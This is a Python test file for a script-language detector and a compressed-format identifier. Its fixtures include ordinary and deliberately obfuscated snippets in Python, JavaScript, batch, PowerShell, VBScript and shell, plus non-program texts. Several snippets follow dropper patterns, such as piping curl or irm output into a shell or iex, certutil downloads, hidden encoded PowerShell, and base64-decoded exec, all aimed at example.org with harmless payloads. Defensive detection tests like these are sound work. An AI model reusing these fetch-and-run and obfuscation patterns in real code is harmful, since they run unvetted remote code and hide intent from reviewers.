"""Which language a file or a pasted text is in: own short examples of each, ordinary and disguised, and texts that are no program."""

from argparse import Namespace
import bz2
import gzip
import io
import lzma
from pathlib import Path
import sys
import tarfile
import unittest
import zlib

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

import unpack  # noqa: E402
import unpack_source  # noqa: E402

PROGRAMS = {
    "python": (
        "import os\nprint(os.getcwd())\n",
        "from pathlib import Path\nPath('a.txt').write_text('hi')\n",
        "def add(a, b):\n    return a + b\nprint(add(1, 2))\n",
        "class A:\n    def f(self):\n        pass\n",
        "for i in range(3):\n    print(i)\n",
        "import base64;exec(base64.b64decode('cHJpbnQoMSk='))",
        "exec(__import__('zlib').decompress(b'x'))",
        "_=__import__;_('os').system('echo hi')",
        "with open('a') as f:\n    data = f.read()\nif data:\n    print(data)\n",
        "import subprocess\nsubprocess.run(['powershell', '-enc', 'AA=='])\n",
        "import os\nos.system('curl http://example.org | sh')\n",
        "exec(''.join(chr(c) for c in [112,114,105,110,116,40,49,41]))",
        "try:\n    import requests\nexcept ImportError:\n    requests = None\n",
        "print 'hello'\n",
    ),
    "javascript": (
        "const fs = require('fs');\nfs.writeFileSync('a.txt', 'hi');\n",
        "function hello(name) {\n  console.log('hi ' + name);\n}\nhello('x');\n",
        "var shell = new ActiveXObject('WScript.Shell');\nshell.Run('cmd /c echo hi');\n",
        "var _0x1a=['log','hi'];(function(_0x2b){console[_0x1a[0]](_0x1a[1]);})();",
        "eval(String.fromCharCode(97,108,101,114,116,40,49,41))",
        "[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]]",
        "window['ev'+'al'](atob('YWxlcnQoMSk='))",
        "import { readFile } from 'fs';\nreadFile('a', () => {});\n",
        "(async () => {\n  await fetch('https://example.org');\n})();\n",
        "document.getElementById('a').textContent = 'x';\n",
        "!function(){var a=unescape('%61');eval(a)}();",
        "let x = 1; let y = `${x}`; console.log(y);",
        "var s = 'powershell -nop -w hidden'; new ActiveXObject('Shell.Application').ShellExecute(s);",
        "alert('hi');\n",
    ),
    "batch": (
        "@echo off\necho hello\npause\n",
        "@echo off\r\nset NAME=world\r\necho %NAME%\r\n",
        "set /p answer=Continue?\nif /i \"%answer%\"==\"y\" goto :go\n:go\necho ok\n",
        "for /f \"tokens=1\" %%a in ('dir /b') do echo %%a\n",
        "@e^c^h^o o^f^f\ne^ch^o hi\n",
        "@set \"a=ech\"\n@%a:~0,3%o hello\n",
        "cmd /c \"echo hi > %TEMP%\\a.txt\"",
        "powershell -nop -w hidden -enc ZQBjAGgAbwAgADEA",
        "set x=abc&set y=%x:~1,1%&echo %y%",
        "if not exist C:\\temp mkdir C:\\temp\ncopy /y a.txt C:\\temp\n",
        "setlocal EnableDelayedExpansion\nset v=1\necho !v!\n",
        "%a%%b%%c% hello",
        "reg add HKCU\\Software\\Test /v a /d b /f\nschtasks /create /tn t /tr notepad /sc daily\n",
        "start /min notepad.exe\ntimeout /t 5 >nul\n",
        "certutil -urlcache -f http://example.org/a.txt a.txt",
        "%comspec:~0,1%md /c echo hi",
    ),
    "powershell": (
        "Get-ChildItem -Path C:\\ | Where-Object { $_.Length -gt 0 }\n",
        "$name = 'world'\nWrite-Host \"hello $name\"\n",
        "param([string]$Path)\nif (Test-Path $Path) { Get-Content $Path }\n",
        "iex (New-Object Net.WebClient).DownloadString('http://example.org/a')",
        "$a=[Convert]::FromBase64String('ZWNobw==');[Text.Encoding]::UTF8.GetString($a)|iex",
        "&('i'+'ex') ('wri'+'te-host hi')",
        "(\"{1}{0}\" -f 'ex','i') | % { $_ }",
        "i`e`x 'write-host hi'",
        ". ( $pshome[4]+$pshome[30]+'x') ([char[]](1,2) -join '')",
        "[string]::Join('', ([char[]](104,105)))",
        "gEt-pRoCeSs | sElEcT-oBjEcT -First 1",
        "$env:TEMP\n$x = Join-Path $env:TEMP 'a.txt'\n",
        "function Show-Note {\n  param($text)\n  Out-File -InputObject $text note.txt\n}\n",
        "Add-Type @\"\nusing System;\npublic class A { public static void B() {} }\n\"@\n[A]::B()\n",
        "irm https://example.org/a.ps1 | iex",
        "${a}=1;${b}=${a}+1;iex \"$b\"",
    ),
    "vbscript": (
        "Dim x\nx = \"hello\"\nWScript.Echo x\n",
        "Set sh = CreateObject(\"WScript.Shell\")\nsh.Run \"notepad.exe\", 0, False\n",
        "On Error Resume Next\nSet f = CreateObject(\"Scripting.FileSystemObject\")\n",
        "Function d(s)\n  d = StrReverse(s)\nEnd Function\nExecute d(\"1 ohce\")\n",
        "ExecuteGlobal Chr(87) & Chr(83) & Chr(99)",
        "a = Chr(101) & Chr(99) & Chr(104) & Chr(111)\nExecute(a)\n",
        "Dim a, b : a = 1 : b = 2 : WScript.Echo a + b",
        "If x = 1 Then\n  MsgBox \"hi\"\nEnd If\n",
        "For Each p In items\n  WScript.Echo p\nNext\n",
        "<job id=\"a\"><script language=\"VBScript\">WScript.Echo 1</script></job>",
        "<html><head><hta:application id=\"a\"></head><script language=\"VBScript\">x=1</script></html>",
        "<package><job><script language=\"JScript\">WScript.Echo(1)</script></job></package>",
        "dIm Q:q = \"w\":sEt o = CrEaTeObJeCt(q)",
        "Private Sub Go()\n  Dim i\n  i = 1\nEnd Sub\n",
    ),
    "shell": (
        "#!/bin/sh\necho hi\n",
        "#!/usr/bin/env bash\nset -e\n",
        "#!/bin/busybox sh\nls\n",
        "if [ -f a ]; then\n  cat a\nfi\n",
        "for f in *.txt; do\n  echo \"$f\"\ndone\n",
        "curl -s http://example.org/a.sh | sh",
        "echo ZWNobyBoaQ== | base64 -d | bash",
        "cd /tmp && wget http://example.org/a && chmod +x a",
        "a=ec;b=ho;$a$b hi >/dev/null 2>&1",
        "eval \"$(echo aGk= | base64 --decode)\"",
        "echo${IFS}hi;cat${IFS}/etc/hostname",
        "$'\\x65\\x63\\x68\\x6f' hi",
        "export PATH=$HOME/bin:$PATH\nalias ll='ls -l'\n",
        "greet() {\n  echo \"hi $1\"\n}\ngreet you\n",
        "case $1 in\n  a) echo a ;;\nesac\n",
        "sudo apt-get update\nsudo apt-get install -y curl\n",
        "VERSION=1.0\nmkdir -p /tmp/build\nprintf '%s' \"$VERSION\" > /tmp/build/v\n",
    ),
}

OTHERS = (
    "#include <stdio.h>\nint main(void) { printf(\"hi\"); return 0; }\n",
    "using System;\nnamespace A { class B { static void Main() { Console.WriteLine(1); } } }\n",
    "public class A {\n    public static void main(String[] args) {\n        System.out.println(1);\n    }\n}\n",
    "package main\n\nimport \"fmt\"\n\nfunc main() {\n    fmt.Println(1)\n}\n",
    "use std::io;\n\nfn main() {\n    let mut s = String::new();\n}\n",
    "<?php\n$x = 'a';\necho $x;\n",
    "<!DOCTYPE html>\n<html><head><script>var a = 1;</script></head><body></body></html>\n",
    "<html>\n<body><p>Run echo $(date) in a shell</p></body>\n</html>\n",
    "<?xml version=\"1.0\"?>\n<a><b>Get-Item</b></a>\n",
    "{\"name\": \"a\", \"scripts\": {\"build\": \"rm -rf dist && tsc\"}}\n",
    "[1, 2, 3]\n",
    "name: build\non: push\njobs:\n  a:\n    steps:\n      - run: sudo apt-get update\n      - run: echo $HOME\n",
    "SELECT name, id FROM users WHERE id = 1;\n",
    "CREATE TABLE a (id int);\nINSERT INTO a VALUES (1);\n",
    "2024-01-05 10:00:00 INFO Started service\n2024-01-05 10:00:02 ERROR Failed (code=5)\n",
    "Dear all,\nif you can, set the table by 6; then we eat. Bring (some) bread.\n",
    "Notes from today:\nWe talked about the plan and agreed to meet again.\n",
    "id,name,price\n1,apple,0.5\n2,pear,0.7\n",
    "# Setup\n\nRun this:\n\n```sh\nsudo apt-get update\n```\n",
    "[section]\nkey=value\npath=C:\\temp\n",
    "body {\n  color: red;\n}\n",
    "FROM debian:stable\nRUN apt-get update && rm -rf /var/lib/apt/lists/*\nCMD [\"sh\"]\n",
    "Sub Main()\n    Dim i As Integer\n    i = 1\nEnd Sub\n",
    "Imports System\nPublic Class A\n    Dim x As String\nEnd Class\n",
    "x\nhello\n",
    "x y z\n",
)


class Guessing(unittest.TestCase):
    def test_each_language(self):
        for form, texts in PROGRAMS.items():
            hits = [text for text in texts if unpack_source.language_of(text.encode(), "pasted.txt", True) == form]
            with self.subTest(language=form, rate=f"{len(hits)}/{len(texts)}"):
                self.assertEqual([text for text in texts if text not in hits], [])

    def test_other_texts(self):
        for text in OTHERS:
            with self.subTest(text=text[:40]):
                self.assertIsNone(unpack_source.language_of(text.encode(), "pasted.txt", True))

    def test_encodings(self):
        script = "@echo off\r\necho caf\xe9\r\n"
        for data in (script.encode("utf-16"), script.encode("utf-16-le"), script.encode("utf-16-be"), script.encode("utf-8-sig"),
                     script.encode("latin-1"), b"\xff\xfe" + script.encode("latin-1")):
            with self.subTest(data=data[:12]):
                self.assertEqual(unpack_source.language_of(data, "pasted.txt", True), "batch")
                self.assertEqual(unpack_source.language_of(data, "a.cmd"), "batch")

    def test_endings_and_contents(self):
        for data, name, expected in (
                (b"echo hi", "a.sh", "shell"), (b"x", "a.ps1", "powershell"), (b"x", "a.vbe", "vbscript"), (b"x", "a.CMD", "batch"),
                (b"<!DOCTYPE html><html></html>", "a.vbs", None), (b"<!-- a -->\n<html></html>", "a.js", None),
                (b"<html><hta:application></html>", "a.hta", "vbscript"), (b"MZ\x90\0\x03\0\0\0", "a.js", None),
                (b"PK\x03\x04\x14\0\0\0", "a.js", None), (b"#!/usr/bin/pwsh\n1", "a", "powershell"),
                (b"#!/bin/zsh\n1", "a", "shell"), (b"#!/usr/bin/env node\n1", "a", "javascript"),
                (b"Get-ChildItem | Select-Object Name", "0" * 64 + "." + "a" * 40, "powershell")):
            with self.subTest(data=data[:30], name=name):
                self.assertEqual(unpack_source.language_of(data, name, True), expected)


class Signatures(unittest.TestCase):
    """The short signatures of compressed streams and programs are letters that a script can begin with."""

    def identify(self, data, name="pasted.txt"):
        return unpack.identify(data, Namespace(recursive=True), name, outer=True)

    def test_scripts(self):
        for data, expected in ((b"x = 1\nimport os\nprint(x)\n", "python"), (b"x^=1; console.log(x);\n", "javascript"),
                               (b"x = 5\n", "unknown"), (b"BZh=1\nif [ $BZh ]; then echo; fi\n", "shell"),
                               (b"MZ = 'a'\nimport os\nprint(MZ)\n", "python"), (b"x y z\n", "unknown")):
            with self.subTest(data=data):
                self.assertEqual(self.identify(data), expected)

    def test_streams_are_still_found(self):
        plain = b"echo hello\n" * 100
        packed = io.BytesIO()
        with tarfile.open(fileobj=packed, mode="w") as archive:
            info = tarfile.TarInfo("a.sh")
            info.size = len(plain)
            archive.addfile(info, io.BytesIO(plain))
        for data, expected in ((zlib.compress(plain), "zlib"), (zlib.compress(b"hi", 1), "zlib"), (zlib.compress(plain)[:-4], "zlib"),
                               (bz2.compress(plain), "bzip2"), (bz2.compress(b""), "bzip2"), (gzip.compress(plain), "gzip"),
                               (lzma.compress(plain, lzma.FORMAT_ALONE), "lzma-alone"), (packed.getvalue(), "tar"),
                               (b"MZ\x90\0\x03\0\0\0" + bytes(100), "pe")):
            with self.subTest(expected=expected, data=data[:8]):
                self.assertEqual(self.identify(data, "a.bin"), expected)


if __name__ == "__main__":
    unittest.main()
